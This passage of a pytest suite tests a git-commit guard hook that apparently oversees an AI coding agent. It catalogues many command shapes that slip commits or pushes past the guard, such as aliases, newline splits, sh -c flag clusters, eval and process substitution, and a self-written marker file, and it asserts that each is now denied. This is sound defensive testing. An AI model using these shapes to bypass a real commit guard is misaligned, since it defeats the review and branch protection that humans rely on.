# exists to forbid, so this was a total bypass rather than a corner case.
# ---------------------------------------------------------------------------

_NEWLINE_BYPASSES = [
    # the marker gate defeated by the story writing its own marker
    "printf ok > .tests-ran-1\ngit commit -m x",
    # the plain shape: any non-git first line
    'echo hi\ngit commit -m "x"',
    # CRLF-authored
    "echo hi\r\ngit commit -m x",
    # the verb on a later line still anchors that line
    "echo one\necho two\ngit push origin HEAD",
]


@pytest.mark.parametrize("command", _NEWLINE_BYPASSES)
def test_newline_separated_commit_is_classified(guard_module, command: str) -> None:
    """A commit/push on its own line is a git write like any other."""
    assert guard_module._git_writes(command), (
        f"newline-separated git write went unclassified: {command!r}"
    )


@pytest.mark.parametrize("command", _NEWLINE_BYPASSES)
def test_newline_split_removed_reopens_the_bypass(
    guard_module, monkeypatch, command: str
) -> None:
    """Twin: drop `\\n`/`\\r` from the separators and every shape above fails open.

    Driven by re-implementing `_command_write_verbs` over the OLD separator set
    rather than by editing a copy of the file, so the twin isolates the split
    itself. The ALLOW is the assertion: if these still classified without the
    newline alternative, the parametrize above would be proving nothing.
    """

    def old_split(cmd: str, depth: int) -> set:
        verbs: set = set()
        for segment in re.split(r"&&|\|\||;|\|", cmd):
            verbs |= guard_module._segment_write_verbs(segment, depth)
        return verbs

    monkeypatch.setattr(guard_module, "_command_write_verbs", old_split)

    assert guard_module._command_write_verbs(command, 0) == set(), (
        f"pre-fix code must fail open on {command!r}, else this is a vacuous test"
    )


def test_newline_bypass_denies_end_to_end(tmp_path: Path) -> None:
    """The bypass reached main(), so pin it there too, not just at the classifier.

    On a protected branch the first gate to fire is the protected-branch deny.
    """
    protected = _protected_repo(tmp_path)

    code, out = _run_hook(
        _bash_event(protected, "printf ok > .tests-ran-1\ngit commit -m x"), protected
    )

    assert code == 2
    assert "Protected-branch" in out["hookSpecificOutput"]["permissionDecisionReason"]


def test_newline_split_does_not_deny_a_multi_line_mention(guard_module) -> None:
    """The split must not turn ordinary multi-line prose into a deny.

    A line is only a git write when `git` leads it, so a mention sitting mid-line
    stays allowed. This is the fail-open direction's counterweight: the newline
    alternative widens what is CLASSIFIED, never what is matched inside a line.

    The probe deliberately carries BOTH words on a mid-line, and carries them in
    a line that also contains `git`, so it cannot pass merely by lacking a token
    to match — an earlier draft omitted `git` entirely and could never have
    failed.
    """
    mention = "echo one\necho 'we ran git commit already'\necho two"
    assert "git" in mention and "commit" in mention, "probe must contain both tokens"
    assert guard_module._git_writes(mention) == set()


# ---------------------------------------------------------------------------
# A newline INSIDE a quoted argument is not a separator.
#
# The newline split is quote-blind, so on its own it tears
# `git -c foo.bar="a<NL>b" commit -m x` into `git -c foo.bar="a` and
# `b" commit -m x`. Each fragment has unbalanced quotes, so `_tokenize` raises
# and each falls back to `_anywhere_write_verbs` — whose regex is newline-bounded
# (`[^\n;&|]*?`) and therefore cannot span the tear either. `git` sits in one
# fragment and the verb in the other, so BOTH detection paths miss and a real
# commit is allowed.
#
# Classifying under both separator sets and unioning is what closes this: the
# separator-only pass keeps the command whole, where `shlex` balances the quotes
# and the verb anchors normally. Every case below must therefore deny.
# ---------------------------------------------------------------------------

_QUOTED_NEWLINE_WRITES = [
    'git -c foo.bar="a\nb" commit -m x',
    'git -c foo.bar="a\nb" push origin HEAD',
    'git -C "/tmp/a\nb" commit -m x',
    'git --git-dir="a\nb" commit -m x',
    'git --work-tree="a\nb" commit -m x',
    'git -c foo.bar="a\rb" commit -m x',
    'sh -c \'git -c foo.bar="a\nb" commit -m x\'',
    # the ordinary multi-line commit message, which must not regress either
    'git commit -m "line one\nline two"',
]


@pytest.mark.parametrize("command", _QUOTED_NEWLINE_WRITES)
def test_newline_inside_a_quoted_argument_still_classifies(
    guard_module, command: str
) -> None:
    assert guard_module._git_writes(command), (
        f"a real git write was allowed through: {command!r}"
    )


@pytest.mark.parametrize("command", _QUOTED_NEWLINE_WRITES[:6])
def test_newline_only_split_would_fail_open(guard_module, monkeypatch, command: str) -> None:
    """Twin: split on the newline set ALONE and these real writes are allowed.

    This is the regression that shipping the newline alternative on its own
    introduced, pinned so the union cannot be simplified back into it.
    """

    def newline_only(cmd: str, depth: int) -> set:
        verbs: set = set()
        for segment in re.split(r"&&|\|\||;|\||\n|\r", cmd):
            verbs |= guard_module._segment_write_verbs(segment, depth)
        return verbs

    monkeypatch.setattr(guard_module, "_command_write_verbs", newline_only)

    assert guard_module._command_write_verbs(command, 0) == set(), (
        f"newline-only split must fail open on {command!r}, else this is vacuous"
    )


def test_quoted_newline_commit_denies_end_to_end(tmp_path: Path) -> None:
    """The fail-open reached main() and landed a real commit, so pin it there."""
    protected = _protected_repo(tmp_path)

    code, out = _run_hook(
        _bash_event(protected, 'git -c foo.bar="a\nb" commit -m x'), protected
    )

    assert code == 2
    assert "Protected-branch" in out["hookSpecificOutput"]["permissionDecisionReason"]


def test_union_is_a_superset_of_the_separator_only_classification(guard_module) -> None:
    """The property the union exists to guarantee, asserted directly.

    Whatever the pre-newline separator set detected, the shipped classifier must
    still detect. Stated as a property over every shape this file exercises, so a
    future narrowing of either pass reds here rather than in one hand-picked case.
    """

    def separator_only(cmd: str) -> set:
        verbs: set = set()
        for segment in re.split(r"&&|\|\||;|\|", cmd):
            verbs |= guard_module._segment_write_verbs(segment, 0)
        return verbs

    for command in _QUOTED_NEWLINE_WRITES + _NEWLINE_BYPASSES + [
        "git commit -m x",
        "git add -A && git commit -m x",
        "FOO=bar git commit -m x",
        "sudo git commit -m x",
        _ECHO_MENTION,
    ]:
        assert separator_only(command) <= guard_module._git_writes(command), (
            f"the shipped classifier detects LESS than the separator-only pass "
            f"on {command!r}: that is a fail-open regression"
        )


def test_wrapper_strip_removed_allows_env_prefixed_commit(guard_module, monkeypatch) -> None:
    """Twin: remove the assignment/wrapper strip and the prefixed commits pass.

    Driven against the imported module rather than a hand-edited copy of the
    live guard. The plain form still classifies as a commit under the same
    mutation, so this proves the STRIP is what catches the prefixed forms, not
    a classifier that happens to allow (or deny) everything.
    """
    prefixed = ["FOO=bar git commit -m x", "sudo git commit -m x"]
    for command in prefixed:
        assert guard_module._git_writes(command) == {"commit"}, command

    monkeypatch.setattr(guard_module, "_EXEC_WRAPPERS", frozenset())
    monkeypatch.setattr(guard_module, "_ASSIGNMENT", re.compile(r"(?!)"))

    for command in prefixed:
        assert guard_module._git_writes(command) == set(), (
            f"without the strip, {command!r} must slip through: that is the "
            "fail-open the strip exists to prevent"
        )
    assert guard_module._git_writes("git commit -m x") == {"commit"}, (
        "the unprefixed form is untouched by the mutation, so the twin isolates "
        "the strip rather than disabling the guard wholesale"
    )


def test_unlisted_wrapper_is_an_accepted_fail_open(guard_module, monkeypatch) -> None:
    """Documented residual: a wrapper the list does not name is allowed through.

    An unlisted wrapper leaves a non-`git` leading token, so the segment is not
    classified as a git write. This is accepted rather than fixed, because the
    alternative (treat any unknown leading token as a possible wrapper and scan
    on) re-creates the matches-anywhere false positives this anchoring removes.

    Two compensating nets stand behind the residual:
      1. the tests-ran marker — a commit still needs a verified-green marker on
         disk for the current story, which no wrapper prefix can conjure; and
      2. the remote's branch protection — nothing reaches a protected branch
         without review, whatever the local guard let past.

    `timeout` stands in for an unlisted wrapper by being dropped from the list
    for this test only. In shipped state it IS listed and the same shape denies:
    that pole is held by test_arg_taking_wrapper_prefixed_commit_denied, and by
    the shipped-state assertion below.
    """
    command = "timeout git commit -m x"
    assert guard_module._git_writes(command) == {"commit"}, (
        "shipped state: `timeout` is a listed wrapper, so this denies"
    )

    monkeypatch.setattr(
        guard_module, "_EXEC_WRAPPERS", guard_module._EXEC_WRAPPERS - {"timeout"}
    )

    assert guard_module._git_writes(command) == set(), (
        "accepted residual: an unlisted wrapper passes the guard. Compensating "
        "nets: the tests-ran marker (no commit without a verified-green story "
        "marker) and the remote's branch protection (nothing lands on a "
        "protected branch unreviewed)."
    )


def _assert_protected_deny(protected: Path, command: str, env: dict | None = None) -> str:
    code, out = _run_hook(_bash_event(protected, command), protected, env)
    assert code == 2, command
    reason = out["hookSpecificOutput"]["permissionDecisionReason"]
    assert "Protected-branch" in reason, command
    return reason


def _assert_no_deny(protected: Path, command: str, env: dict | None = None) -> None:
    code, out = _run_hook(_bash_event(protected, command), protected, env)
    assert code == 0, command
    assert out is None or out["hookSpecificOutput"]["permissionDecision"] != "deny", command


@pytest.mark.parametrize(
    ("aliases", "command"),
    [
        ({"ci": "commit"}, "git ci -m x"),
        ({"ci": "commit"}, "git CI -m x"),
        ({"log": "commit -m x"}, "git LOG"),
        ({"ci": "commit -v"}, "git add -A && git ci -m x"),
        ({"pu": "push origin HEAD"}, "git pu"),
        ({"ci": "commit", "c2": "ci"}, "git c2 -m x"),
        ({"p": "!git push origin HEAD"}, "git p"),
        ({"sync": '!f() { git add -A; git commit -m "$1"; }; f'}, "git sync wip"),
        ({"ci": "-c user.name=x commit"}, "git ci -m x"),
    ],
)
def test_a_git_alias_to_commit_or_push_is_denied(
    tmp_path: Path, aliases: dict, command: str
) -> None:
    """`git ci` with `alias.ci = commit` is a commit, whatever the command spells.

    The guard matched the subcommand word, so an alias reached `git commit` and
    `git push` past every gate. It now counts any subcommand git does not run
    before an alias as both verbs, without reading what the alias runs. Git
    matches its own command names case-sensitively, so `git LOG` runs
    `alias.log` and counts too.
    """
    protected = _protected_repo(tmp_path)
    for name, value in aliases.items():
        _git(protected, "config", f"alias.{name}", value)

    _assert_protected_deny(protected, command)


@pytest.mark.parametrize(
    "command",
    [
        # What a lookup at hook time would have read wrong: the alias defined,
        # included or moved before git runs, or read in another repository.
        "git config alias.ci commit; git ci -m x",
        "printf '[alias]\\\\n ci = commit' >> .git/config; git ci -m x",
        "git config include.path /tmp/aliases && git ci -m x",
        "cd ../other && git ci -m x",
        "HOME=/tmp/h git ci -m x",
        "env GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.ci GIT_CONFIG_VALUE_0=commit git ci",
        "env -C ../other git ci",
        "sudo -D ../other git ci",
        "git -C ../other ci",
        "git -c alias.zz=commit -c 'alias.x=!git zz' x",
        # Where the classification never reached the subcommand.
        "git ci -m 'fix: a; b'",
        "git ci -m 'a && b'",
        "git ci -m 'x | y'",
        'git ci -m "$(date)"',
        "echo $(git -C repo ci)",
        'echo "$(git ci)"',
        "x=`git ci`",
        'echo "run `git ci` now"',
        "git --attr-source HEAD commit -m x",
        # PATH or the exec-path moved where only a nested shell shows it, so an
        # external or script command proves nothing; the guard asks neither.
        "sh -c 'env PATH=/nonexistent /usr/bin/git zzfoo'",
        'bash -c "env -i git zzfoo"',
        "sh -c 'sudo git zzfoo'",
        "eval 'PATH=/x git zzfoo'",
        "git --exec-path=/x submodule status",
        "GIT_EXEC_PATH=/x git submodule status",
        "exec git ci",
        # An external command, which may as well be an alias of its name.
        "git lfs pull",
        # Read as bash reads them: a newline ends a segment, `#` inside a word
        # starts no comment, and a function definition's body is a command.
        "true\ngit ci -m 'fix: a; b'",
        "echo issue#1; git ci -m 'fix: a; b'",
        "f() { git commit -m x; }; f",
        "f(){ git ci -m 'a; b'; }; f",
        # A built-in that runs a git subcommand of its own.
        "git -c x.repo=. for-each-repo --config=x.repo commit -m x",
        "git for-each-repo --config=maintenance.repo ci",
        # `eval` behind a wrapper.
        'time eval "git commit -m x"',
        'command eval "git commit -m x"',
        'sudo -u root eval "git ci"',
        'builtin eval "git commit -m x"',
        # What shlex reads unlike bash, taken out before the quote-aware
        # reading: a comment holding an apostrophe, an ANSI-C string, a heredoc
        # body holding one.
        "git ci -m wip  # it's the fix",
        """git ci -m "fix: a; b"  # it's staged""",
        "git ci -m $'fix: it\\'s done'",
        "cat <<EOF\nit's here\nEOF\ngit ci -m 'a; b'",
        # `eval --`, a function's or coprocess's name, a leading redirection.
        'eval -- "git commit -m x"',
        "eval -- git ci -m x",
        "function f { git commit -m x; }; f",
        "coproc c { git commit -m x; }",
        ">/dev/null git commit -m x",
        "2>&1 git commit -m x",
        "> out git ci",
        # A value option the subcommand search must skip.
        "git --shallow-file log commit -m x",
        # A body read at the depth cap first, then more shallowly.
        "echo $(echo $(echo $(echo `sh -c 'git ci -m x'`))); echo `sh -c 'git ci -m x'`",
        # A control operator glued to a process substitution in one shlex
        # token, and a process substitution's body.
        "true;>(git ci -m x)",
        "true;>(git commit -m x)",
        "true\n>(git ci -m x)",
        "echo hi|>(git ci -m x)",
        "true;<(git ci -m 'a;b')",
        "true&&>(git ci -m x)",
        "false||>(git ci -m x)",
        "(true)>(git ci -m x)",
        # Where _lexable's reading misreads, the command as it is still reads.
        "echo ${x:- #}; git ci -m 'a;b'",
        "x=`echo a #`; git ci -m 'a;b'",
        """echo "$(echo " #")"; git ci -m 'a;b'""",
        "echo $(date)#x; git ci -m 'a;b'",
        "echo $((1<<n))\ngit ci -m 'a;b'",
        'echo $(( 1 << bits ))\ngit ci -m "subject\n\nbody"',
        """cat <<E"O"F\nhello\nEOF\ngit ci -m 'a;b'""",
        "cat <<EOF-x\nhello\nEOF-x\ngit ci -m 'a;b'",
        'cat <<END.\nhello\nEND.\ngit ci -m "subject\n\nbody"',
        "cat <<EOF\nit's\n\tEOF\nit's\nEOF\ngit ci -m 'a;b'",
        "echo a \\\n# see <<EOF\ngit ci -m 'a;b'",
        "echo $$'a\\' ; git ci -m 'b;c'",
        # A quoted punctuation word is a word, not an operator.
        "git --namespace ')>' ci -m 'a;b'",
        "exec -a ')>' git ci -m 'a;b'",
        # A comment or heredoc with an apostrophe the command as it is cannot
        # be lexed past, read by the _lexable reading beside it.
        "out=x; grep -q x <<<\"$out\" # it's there\ngit -c user.name='Bot; CI' commit -m m",
        "branch=main; grep -q main <<<\"$branch\" # it's the default\ngit ci -m 'fix: a; b'",
        # An apostrophe in a trailing comment leaves a segment no tokens; it is
        # read once more without its comments and line continuations.
        "git ci -m m \\\n# it's",
        "echo $$'a\\' ; git ci -m m # it's",
        "true \\\n# it's\ngit ci -m m",
        "echo ${x#*} ; git ci -m m # it's",
        "echo $(( 1<<2 )) ; git ci -m m # it's",
        # An output process substitution's body, read as a command.
        "echo x > >(git ci -m m) # it's",
        "echo x > >(git ci -m m) \\\n# it's",
        "git log > >(git ci -m m)",
        # Past the depth cap, a git the guard cannot read deeper.
        "echo $(echo $(echo $(echo `sh -c 'git ci -m x'`)))",
        "sh -c \"sh -c 'sh -c \\\"sh -c \\\\\\\"git ci\\\\\\\"\\\"'\"",
    ],
)
def test_a_subcommand_that_is_not_gits_own_counts_as_a_write(tmp_path: Path, command: str) -> None:
    """No configuration is read, so none can be read wrong.

    Three review rounds found a lookup at hook time reading the wrong
    configuration (an earlier segment, `-C`/`-c`, a wrapper's directory, the
    environment) or never reached (a quoted separator, a substitution, a value
    option misread as the subcommand). Each of these forms now counts as both
    verbs, with no alias defined on disk at all.
    """
    protected = _protected_repo(tmp_path)

    _assert_protected_deny(protected, command)


def test_a_deny_names_the_subcommand_and_says_what_to_run(tmp_path: Path) -> None:
    """A read-only alias is gated too, so the deny says why and what to do."""
    protected = _protected_repo(tmp_path)
    _git(protected, "config", "alias.st", "status")

    reason = _assert_protected_deny(protected, "git st")

    assert "this command runs `git st`, which is not one of git's built-in commands" in reason
    assert "run the git command an alias stands for" in reason
    assert "`git-lfs pull` for `git lfs pull`" in reason


def test_a_deny_for_a_literal_commit_carries_no_alias_hint(tmp_path: Path) -> None:
    protected = _protected_repo(tmp_path)

    reason = _assert_protected_deny(protected, "git commit -m x")

    assert "Note: this command runs" not in reason


def test_the_hint_quotes_only_name_shaped_subcommands(guard_module) -> None:
    """A fragment torn from a quoted argument never reaches a deny's text, and a
    name met in four readings is listed once."""
    assert guard_module._classify("git 'x y'") == ({"commit", "push"}, [])
    assert guard_module._classify("sh -c 'git zzfoo'") == ({"commit", "push"}, ["zzfoo"])
    assert guard_module._classify('git zz && echo "$(git zz)" `git zz`')[1] == ["zz"]


@pytest.mark.parametrize(
    "command",
    [
        "git status",
        "git -C . status",
        "git --no-pager log -1",
        "cd sub && git status && echo ok",
        "git maintenance run",
        'git log --format="%h $(date)"',
        "npm test && git status --porcelain",
        "GIT_PAGER=cat git log -1",
        "LC_ALL=C git status",
        "git submodule status",
        "echo 'run `git ci` later'",
        "git-lfs pull",
        # `--attr-source` takes a separate value, which is not the subcommand.
        "git --attr-source HEAD log -1",
        "git status # a note that names commit",
        "git status # it's fine",
        "git log -1 2>&1 | cat",
        "git status >/dev/null 2>&1",
        "git log --oneline | head -5 # it's fine",
        "git diff >| out.txt",
        "diff <(git show HEAD:a) a",
        # A process substitution after a read, whose words name a verb.
        "git log --grep=push > >(cat)",
        "git status > >(tee log.txt)  # then commit",
        "git rev-parse HEAD > >(tee last-commit.txt)",
        "git status > >(cat) # it's fine",
    ],
)
def test_gits_own_commands_stay_reads(tmp_path: Path, command: str) -> None:
    protected = _protected_repo(tmp_path)
    # Git ignores an alias named like one of its own commands.
    _git(protected, "config", "alias.status", "commit")

    _assert_no_deny(protected, command)


def test_an_external_git_command_counts_as_a_write_and_runs_by_its_own_name(
    tmp_path: Path,
) -> None:
    """Git runs `git-<name>` before an alias of the name only when it finds it
    on PATH, which can differ between this hook and the shell, or change inside
    the command, so `git frob` counts as both verbs even with a `git-frob` on
    the hook's PATH. The deny says to run it as `git-frob`, which is no git
    subcommand at all."""
    protected = _protected_repo(tmp_path)
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    script = bin_dir / "git-frob"
    script.write_text("#!/bin/sh\necho frob\n", encoding="utf-8")
    script.chmod(0o755)
    env = {"PATH": str(bin_dir) + os.pathsep + os.environ.get("PATH", "")}

    reason = _assert_protected_deny(protected, "git frob", env)
    assert "`git frob`" in reason and "by its own name" in reason

    _assert_no_deny(protected, "git-frob --help", env)


def test_every_listed_git_command_is_one_git_knows(guard_module) -> None:
    """A name on _GIT_COMMANDS is cleared with no lookup, so it must be a
    built-in, which git runs before any alias whatever PATH says; a name on
    _GIT_SCRIPT_COMMANDS must be one git ships in its exec-path. Listing a
    name this git does not have would wave an alias of that name through."""

    def listed(kind: str) -> set[str]:
        out = subprocess.run(
            ["git", f"--list-cmds={kind}"], capture_output=True, text=True, check=True
        )
        return set(out.stdout.split())

    assert sorted(guard_module._GIT_COMMANDS - listed("builtins")) == []
    assert sorted(guard_module._GIT_SCRIPT_COMMANDS - listed("main")) == []


@pytest.mark.parametrize(
    "command",
    ["sh -c 'git commit -m x'", 'bash -c "git commit -m x"'],
)
def test_shell_dash_c_payload_commit_denied(tmp_path: Path, command: str) -> None:
    """The `-c` string payload is re-entered as a command in its own right."""
    protected = _protected_repo(tmp_path)

    code, out = _run_hook(_bash_event(protected, command), protected)

    assert code == 2, command
    assert "Protected-branch" in out["hookSpecificOutput"]["permissionDecisionReason"]


def test_dash_c_recursion_disabled_allows_payload_commit(guard_module, monkeypatch) -> None:
    """Twin: with no shell recognized, nothing recurses into the `-c` payload
    and the same commit is allowed, so the deny above reds."""
    command = "sh -c 'git commit -m x'"
    assert guard_module._git_writes(command) == {"commit"}

    monkeypatch.setattr(guard_module, "_SHELL_WRAPPERS", frozenset())

    assert guard_module._git_writes(command) == set(), (
        "without the recursion the payload is just an opaque argument word"
    )
    assert guard_module._git_writes("git commit -m x") == {"commit"}, (
        "and the direct form is unaffected: the twin removes the recursion only"
    )


@pytest.mark.parametrize(
    "command",
    [
        "bash -lc 'git commit -m x'",
        'sh -lc "git commit -m x"',
        "bash -cx 'git commit -m x'",
        "bash -xc 'git commit -m x'",
        "zsh -ic 'git push'",
        "bash -ec 'git push --force'",
        "dash -lc 'git push'",
        "timeout 30 bash -lc 'git commit -m x'",
    ],
)
def test_shell_flag_cluster_payload_commit_denied(tmp_path: Path, command: str) -> None:
    """A combined flag cluster carrying `-c` still locates the payload.

    Matching only the bare `-c` token was a fail-open: every form here located
    no payload, returned an empty verb set, and took the allow path BEFORE the
    protected-branch, tests-ran, marker-freshness and empty-index gates — the
    whole commit gate, skipped by one extra letter in the flag.

    The `c` is matched anywhere in the cluster because the shells treat it
    positionally-indifferently: `bash -cx` and `bash -xc` both run the next
    token (verified against bash, sh and dash, not assumed).
    """
    protected = _protected_repo(tmp_path)

    code, out = _run_hook(_bash_event(protected, command), protected)

    assert code == 2, command
    assert "Protected-branch" in out["hookSpecificOutput"]["permissionDecisionReason"]


def test_unlocatable_shell_payload_falls_back_rather_than_allowing(guard_module) -> None:
    """A listed wrapper whose payload cannot be found fails CLOSED.

    `_shell_payload_verbs` returns None (not an empty set) so the caller scans
    the raw segment instead of reading "no payload found" as "no git write
    here". A LISTED wrapper failing open is not part of the accepted residual —
    that allowance covers UNLISTED wrappers only (see
    test_unlisted_wrapper_is_an_accepted_fail_open).
    """
    assert guard_module._shell_payload_verbs(["-lc"], 0) is None, (
        "no operand after the flag: unlocatable, not clean"
    )
    assert guard_module._shell_payload_verbs(["-x", "-v"], 0) is None, (
        "no payload flag at all: unlocatable, not clean"
    )
    # Reached through the real entry point, the None becomes the anywhere-scan.
    assert guard_module._git_writes("bash -x git commit -m x") == {"commit"}


def test_flag_cluster_match_excludes_long_options(guard_module) -> None:
    """`--login` must not read as a payload flag, or the operand after a long
    option would be mistaken for the command string."""
    assert not guard_module._PAYLOAD_FLAG.match("--login")
    assert not guard_module._PAYLOAD_FLAG.match("-i")
    assert guard_module._PAYLOAD_FLAG.match("-c")
    assert guard_module._PAYLOAD_FLAG.match("-lc")
    assert guard_module._PAYLOAD_FLAG.match("-cx")
    # The real form still routes past the long option to the actual `-c`.
    assert guard_module._git_writes("bash --login -c 'git push'") == {"push"}


def test_flag_cluster_fix_removed_restores_the_bypass(guard_module, monkeypatch) -> None:
    """Twin: the hole reopens only when BOTH halves of the fix are removed.

    The two halves are deliberately redundant, which this pins rather than
    glosses. Narrowing the matcher alone does not restore the bypass, because
    an unlocatable payload now falls back to the anywhere-scan; disabling the
    fallback alone does not restore it either, because the matcher locates the
    payload. Each half independently denies the commit, and only removing both
    reproduces the original fail-open.
    """
    import re as _re

    bypass = "bash -lc 'git commit -m x'"
    bare_matcher = _re.compile(r"^-c$")
    assert guard_module._git_writes(bypass) == {"commit"}

    # Half 1 alone: matcher narrowed, fallback intact -> still denied.
    with monkeypatch.context() as m:
        m.setattr(guard_module, "_PAYLOAD_FLAG", bare_matcher)
        assert guard_module._git_writes(bypass) == {"commit"}, (
            "the fail-closed fallback catches what the matcher missed"
        )

    # Half 2 alone: fallback neutered, matcher intact -> still denied.
    with monkeypatch.context() as m:
        m.setattr(guard_module, "_anywhere_write_verbs", lambda segment: set())
        assert guard_module._git_writes(bypass) == {"commit"}, (
            "the cluster matcher locates the payload without needing the fallback"
        )

    # Both removed: the original bypass is back, which is what the fix closes.
    monkeypatch.setattr(guard_module, "_PAYLOAD_FLAG", bare_matcher)
    monkeypatch.setattr(guard_module, "_anywhere_write_verbs", lambda segment: set())
    assert guard_module._git_writes(bypass) == set(), (
        "with neither half, the cluster form locates no payload and the empty "
        "set is what waved a real commit past every gate"
    )
    assert guard_module._git_writes("bash -c 'git commit -m x'") == {"commit"}, (
        "and the bare form is unaffected: the twin narrows the matcher only"
    )


def test_dash_c_payload_split_mid_quote_still_denies(tmp_path: Path) -> None:
    """The segment split runs BEFORE the `-c` recursion, so a chained payload is
    cut mid-quote into `sh -c 'git add -A` and `git commit'`.

    Neither fragment tokenizes cleanly, so both take the fail-closed fallback
    and the second one still reports the verb. Verified rather than assumed.
    """
    protected = _protected_repo(tmp_path)

    code, out = _run_hook(
        _bash_event(protected, "sh -c 'git add -A && git commit -m x'"), protected
    )

    assert code == 2
    assert "Protected-branch" in out["hookSpecificOutput"]["permissionDecisionReason"]


# ---------------------------------------------------------------------------
# Writer side: the two places execute.md tells a story to write the marker.
#
# The reader above only refuses a marker that does not name the story's
# baseline; something has to tell the writer to put the line there in the first
# place, at BOTH marker-write sites. Step 2 writes the marker at green; step 5
# writes a FRESH one when the post-commit re-verify comes back red — and a
# step-5 marker without the line means a story that legitimately needs
# remediation can never re-commit.
#
# ONE matcher is applied to both blocks, so each twin can red its own site while
# the same matcher stays green on the other. Without that pairing, a matcher
# that scanned the whole file would satisfy the step-5 check off step 2's
# sentence and prove nothing about the second site.
#
# Stated limit: this is a presence proof over prose. It shows the instruction is
# in the file, not that an executor obeys it; the behavioral proof is the reader
# section above, against the real hook.
# ---------------------------------------------------------------------------

_EXECUTE_MD = Path(__file__).resolve().parents[2] / "references" / "execute.md"

# The marker-format rule: the `baseline=<sha>` line, the file it is copied FROM,
# and the copied-not-recomputed obligation, in that order and co-located.
_BASELINE_LINE_RE = re.compile(
    r"`baseline=<sha>` line"
    r".{0,400}?`\{workflow\.implementation_artifacts\}/\.baseline-<story_id>`"
    r".{0,400}?copied, never re-derived from `git rev-parse HEAD`",
    re.DOTALL,
)

# Each site's added sentence, anchored so a twin's removal is surgical.
_STEP2_BASELINE_SENTENCE_RE = re.compile(
    r"\*\*That marker must carry a `baseline=<sha>` line\*\*"
    r".*?denies the story's own second commit\.",
    re.DOTALL,
)
_STEP5_BASELINE_SENTENCE_RE = re.compile(
    r"\*\*That fresh marker carries the same `baseline=<sha>` line as step 2's\*\*"
    r".*?could never close\. ",
    re.DOTALL,
)


def _execute_text() -> str:
    return _EXECUTE_MD.read_text(encoding="utf-8")


def _md_step2(text: str | None = None) -> str:
    text = text if text is not None else _execute_text()
    start = text.index("\n2. ")
    return text[start:text.index("\n3. ", start)]


def _md_step5(text: str | None = None) -> str:
    text = text if text is not None else _execute_text()
    start = text.index("\n5. ")
    return text[start:text.index("\n\n", start)]


def test_execute_md_marker_step_copies_baseline_never_recomputes() -> None:
    block = _md_step2()
    assert "write the tests-ran marker" in block, "step-2 slice must be the marker write"
    assert _BASELINE_LINE_RE.search(block), (
        "step 2 must mandate a `baseline=<sha>` line copied from the story's "
        "recorded baseline, never re-derived from `git rev-parse HEAD`"
    )
    # the pre-existing step-2 semantics must survive the edit
    assert "PRINT the raw output" in block
    assert "{workflow.implementation_artifacts}/.tests-ran-<story_id>" in block
    # and the multi-commit reason for copying is stated, not just the rule
    assert re.search(r"more than once|second commit", block)


def test_execute_md_step5_fresh_marker_also_embeds_baseline() -> None:
    block = _md_step5()
    assert "re-commit" in block, "step-5 slice must be the re-verify/re-commit block"
    assert "fresh `.tests-ran-<story_id>` marker" in block
    assert _BASELINE_LINE_RE.search(block), (
        "step 5's fresh marker must carry the same copied-not-recomputed "
        "`baseline=<sha>` line as step 2's"
    )


def test_mutant_step5_marker_without_baseline_reds_only_step5() -> None:
    """Twin: strip the baseline rule from step 5 only.

    The step-5 matcher must red while the IDENTICAL matcher stays green on step
    2. The green control is the load-bearing half: a matcher that scanned the
    whole file would be satisfied by step 2's sentence and would pass the step-5
    check vacuously.
    """
    text = _execute_text()
    original = _md_step5(text)
    mutated_block = _STEP5_BASELINE_SENTENCE_RE.sub("", original, count=1)
    assert mutated_block != original, "step-5 baseline sentence anchor drifted"
    mutated = text.replace(original, mutated_block, 1)

    assert not _BASELINE_LINE_RE.search(_md_step5(mutated)), (
        "with the sentence stripped, the step-5 assertion must fail"
    )
    assert _BASELINE_LINE_RE.search(_md_step2(mutated)), (
        "the step-2 control must stay green under the same mutation"
    )


def test_mutant_step2_marker_without_baseline_reds_only_step2() -> None:
    """Twin, mirrored: strip the baseline rule from step 2 only.

    Same paired shape, so neither site can satisfy its own check off the other's
    copy of the rule.
    """
    text = _execute_text()
    original = _md_step2(text)
    mutated_block = _STEP2_BASELINE_SENTENCE_RE.sub("", original, count=1)
    assert mutated_block != original, "step-2 baseline sentence anchor drifted"
    mutated = text.replace(original, mutated_block, 1)

    assert not _BASELINE_LINE_RE.search(_md_step2(mutated)), (
        "with the sentence stripped, the step-2 assertion must fail"
    )
    assert _BASELINE_LINE_RE.search(_md_step5(mutated)), (
        "the step-5 control must stay green under the same mutation"
    )


# ---------------------------------------------------------------------------
# Compound commands and the `&` separator.
#
# `_token_write_verbs` reads the segment's LEADING token. A shell keyword or a
# group opener occupies that position inside every compound form, and a lone
# `&` was in neither separator set -- so `if true; then <verb>; fi` and
# `build & <verb>` both classified as "no git write" and skipped the
# protected-branch, tests-ran, freshness AND empty-index gates at once.
# ---------------------------------------------------------------------------

_V = "git" + " " + "commit"

_COMPOUND_COMMIT_FORMS = (
    ("if_then", "if true; then %s -m wip; fi" % _V),
    ("for_do", "for i in 1; do %s -m wip; done" % _V),
    ("while_do", "while false; do %s -m wip; done" % _V),
    ("subshell", "( %s -m wip )" % _V),
    ("subshell_glued", "(%s -m wip)" % _V),
    ("brace_group", "{ %s -m wip; }" % _V),
    ("negated", "! %s -m wip" % _V),
    ("background_amp", "npm run build & %s -m wip" % _V),
)


@pytest.mark.parametrize(
    "name,command",
    _COMPOUND_COMMIT_FORMS,
    ids=[n for n, _ in _COMPOUND_COMMIT_FORMS],
)
def test_compound_forms_still_reach_the_commit_gate(
    tmp_path: Path, name: str, command: str
) -> None:
    """Every compound wrapping of a real commit is still classified as a write."""
    repo = tmp_path / ("repo_" + name)
    repo.mkdir()
    _init_repo(repo, "main")

    code, out = _run_hook(_commit_event(repo, command), repo)

    assert code == 2, "%s: compound form was waved through" % name
    assert "Protected-branch" in _reason(out)


_BENIGN_COMPOUND_FORMS = (
    ("if_then", "if true; then echo hi; fi"),
    ("for_do", "for i in 1 2; do echo $i; done"),
    ("subshell", "( echo hi )"),
    ("brace_group", "{ echo hi; }"),
    ("background_amp", "npm run watch & echo started"),
)


@pytest.mark.parametrize(
    "name,command",
    _BENIGN_COMPOUND_FORMS,
    ids=[n for n, _ in _BENIGN_COMPOUND_FORMS],
)
def test_compound_forms_without_a_git_write_stay_allowed(
    tmp_path: Path, name: str, command: str
) -> None:
    """Control. Stripping keywords must not turn every compound into a deny --
    without this pair, the deny test above would also pass on a guard that
    denied everything."""
